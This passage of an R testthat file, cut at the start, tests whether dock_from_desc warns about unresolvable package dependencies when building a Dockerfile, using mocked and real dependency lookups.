  skip_if(is_rdevel, "skip on R-devel")
  path <- withr::local_tempdir()
  withr::local_dir(path)
  writeLines(
    c(
      "Package: demo",
      "Version: 0.0.1",
      "Imports: cli, missingpkgb, missingpkga"
    ),
    "DESCRIPTION"
  )
  fake_pd <- data.frame(
    package = c("cli", "missingpkgb", "missingpkga"),
    is_cran = c(TRUE, TRUE, TRUE),
    installed = c("3.6.6", NA, NA),
    available = c("3.6.6", NA, NA),
    stringsAsFactors = FALSE
  )
  testthat::local_mocked_bindings(
    dev_package_deps = function(...) fake_pd,
    .package = "remotes"
  )
  expect_warning(
    dock <- dock_from_desc("DESCRIPTION", sysreqs = FALSE),
    "missingpkga, missingpkgb.*Remotes"
  )
  expect_s3_class(dock, "Dockerfile")
})

test_that("dock_from_desc does not warn for uninstalled CRAN packages, offline installed packages, or Remotes (#127)", {
  skip_if(is_rdevel, "skip on R-devel")
  path <- withr::local_tempdir()
  withr::local_dir(path)
  writeLines(
    c(
      "Package: demo",
      "Version: 0.0.1",
      "Imports: cli, crandep, emo",
      "Remotes: hadley/emo"
    ),
    "DESCRIPTION"
  )
  fake_pd <- data.frame(
    package = c("cli", "crandep", "emo"),
    is_cran = c(TRUE, TRUE, FALSE),
    installed = c("3.6.6", NA, NA),
    available = c(NA, "1.0.0", emo_head),
    stringsAsFactors = FALSE
  )
  fake_pd$remote <- list(
    list(),
    list(),
    structure(
      list(username = "hadley", repo = "emo"),
      class = c("github_remote", "remote")
    )
  )
  testthat::local_mocked_bindings(
    dev_package_deps = function(...) fake_pd,
    .package = "remotes"
  )
  expect_no_warning(
    dock <- dock_from_desc("DESCRIPTION", sysreqs = FALSE)
  )
  expect_s3_class(dock, "Dockerfile")
})

test_that("dock_from_desc warns for an unresolvable dependency with real remotes::dev_package_deps (#127)", {
  skip_on_cran()
  skip_if_offline()
  skip_if(is_rdevel, "skip on R-devel")
  path <- withr::local_tempdir()
  withr::local_dir(path)
  writeLines(
    c(
      "Package: demo",
      "Version: 0.0.1",
      "Imports: cli, nonexistentpkg12345"
    ),
    "DESCRIPTION"
  )
  expect_warning(
    dock <- dock_from_desc("DESCRIPTION", sysreqs = FALSE),
    "nonexistentpkg12345.*Remotes"
  )
  expect_s3_class(dock, "Dockerfile")
})
